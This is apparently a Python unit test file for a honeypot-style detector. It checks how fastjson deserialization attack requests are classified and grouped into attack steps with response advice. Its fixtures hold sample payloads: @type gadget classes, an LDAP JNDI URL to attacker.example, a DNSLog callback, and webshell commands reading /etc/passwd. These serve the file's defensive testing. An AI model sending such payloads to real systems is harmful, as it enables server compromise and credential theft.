"""fastjson 演示链路测试：分类、家族识别、步骤与建议。"""
from __future__ import annotations

import unittest
from types import SimpleNamespace

from app.collectors import httpd
from app.services import families


def rec(body="", path="/api/user", method="POST", status=200, ip="203.0.113.50"):
    return {"ts": "2026-12-15T01:00:00+00:00", "src_ip": ip, "method": method,
            "path": path, "body": body, "ua": "Java/1.8.0_301", "status": status}


def ev(etype, stage, sev, cmd, eventid):
    return SimpleNamespace(event_type=etype, stage=stage, severity=sev,
                           command=cmd, eventid=eventid, raw="")


FASTJSON_EVENTS = [
    ev("http_request", "recon", 15, "GET /api/user?id=1", "http.request"),
    ev("http_request", "recon", 30, "POST /api/user {bad json", "http.error"),
    ev("exploit_attempt", "initial_access", 80, "POST /api/user @type", "http.fastjson.autotype"),
    ev("exploit_attempt", "execution", 92, "POST /api/user JdbcRowSetImpl", "http.fastjson.jndi"),
    ev("exploit_attempt", "execution", 90, "POST /api/user TemplatesImpl", "http.fastjson.templates"),
    ev("exploit_attempt", "execution", 86, "POST /api/user Inet4Address", "http.fastjson.dnslog"),
    ev("webshell_access", "execution", 93, "GET /shell.jsp?cmd=id", "http.webshell"),
    ev("command_exec", "execution", 88, "POST /api/exec", "http.exec"),
    ev("command_exec", "credential_access", 85,
       "GET /shell.jsp?cmd=cat%20/etc/passwd", "http.cred.read"),
]


class TestHttpClassify(unittest.TestCase):
    def test_autotype(self):
        eid, etype, stage, sev = httpd.classify(rec(body='{"@type":"java.lang.AutoCloseable"}'))
        self.assertEqual(eid, "http.fastjson.autotype")
        self.assertEqual(stage, "initial_access")
        self.assertGreaterEqual(sev, 80)

    def test_jndi(self):
        eid, _t, stage, sev = httpd.classify(rec(body='{"@type":"com.sun.rowset.JdbcRowSetImpl"}'))
        self.assertEqual(eid, "http.fastjson.jndi")
        self.assertEqual(stage, "execution")
        self.assertEqual(sev, 92)

    def test_ldap_without_class(self):
        eid, *_ = httpd.classify(rec(body='{"url":"ldap://attacker.example/x"}'))
        self.assertEqual(eid, "http.fastjson.jndi")

    def test_templates(self):
        eid, *_ = httpd.classify(rec(body='{"@type":"...TemplatesImpl","_bytecodes":["x"]}'))
        self.assertEqual(eid, "http.fastjson.templates")

    def test_dnslog(self):
        eid, *_ = httpd.classify(rec(body='{"@type":"java.net.Inet4Address","val":"x.dnslog.cn"}'))
        self.assertEqual(eid, "http.fastjson.dnslog")

    def test_webshell(self):
        eid, etype, stage, _ = httpd.classify(rec(method="GET", path="/shell.jsp?cmd=id"))
        self.assertEqual(eid, "http.webshell")
        self.assertEqual(stage, "execution")

    def test_cred_read(self):
        eid, _t, stage, _ = httpd.classify(rec(method="GET", path="/shell.jsp?cmd=cat%20/etc/passwd"))
        self.assertEqual(eid, "http.cred.read")
        self.assertEqual(stage, "credential_access")

    def test_normal_probe(self):
        eid, etype, stage, sev = httpd.classify(rec(method="GET", path="/api/user?id=1", body=""))
        self.assertEqual(stage, "recon")
        self.assertLessEqual(sev, 20)

    def test_error_probe(self):
        _eid, _t, stage, sev = httpd.classify(rec(body="{bad", status=500))
        self.assertEqual(stage, "recon")
        self.assertEqual(sev, 30)

    def test_normalize_shape(self):
        n = httpd.normalize(rec(body='{"@type":"x"}'))
        for key in ("source", "eventid", "event_type", "stage", "severity",
                    "src_ip", "command", "raw", "dedup_key", "ts"):
            self.assertIn(key, n)
        self.assertEqual(n["source"], "httpd")
        self.assertEqual(n["src_ip"], "203.0.113.50")


class TestFamilies(unittest.TestCase):
    def test_describe_fastjson(self):
        self.assertEqual(families.describe(FASTJSON_EVENTS), ("fastjson", "Fastjson 反序列化攻击"))

    def test_describe_none_for_ssh(self):
        evs = [ev("command", "discovery", 45, "whoami", "cowrie.command.input")]
        self.assertIsNone(families.describe(evs))

    def test_steps_ordered(self):
        steps = families.fastjson_steps(FASTJSON_EVENTS)
        titles = [s["title"] for s in steps]
        self.assertEqual(titles, [
            "接口探测", "畸形 JSON 探错", "autoType 探测", "JNDI 注入（LDAP/RMI）",
            "TemplatesImpl 字节码", "DNSLog 外带", "WebShell 访问", "命令执行", "凭据文件读取",
        ])

    def test_steps_count_and_sample(self):
        steps = {s["title"]: s for s in families.fastjson_steps(FASTJSON_EVENTS)}
        self.assertEqual(steps["JNDI 注入（LDAP/RMI）"]["count"], 1)
        self.assertIn("JdbcRowSetImpl", steps["JNDI 注入（LDAP/RMI）"]["sample"])

    def test_actions_priorities(self):
        acts = families.fastjson_actions("203.0.113.50")
        self.assertTrue(acts)
        self.assertEqual(acts[0]["priority"], 1)
        self.assertIn("203.0.113.50", acts[0]["action"])
        joined = " ".join(a["action"] for a in acts)
        self.assertIn("fastjson", joined)
        self.assertIn("WebShell", joined)


if __name__ == "__main__":
    unittest.main()
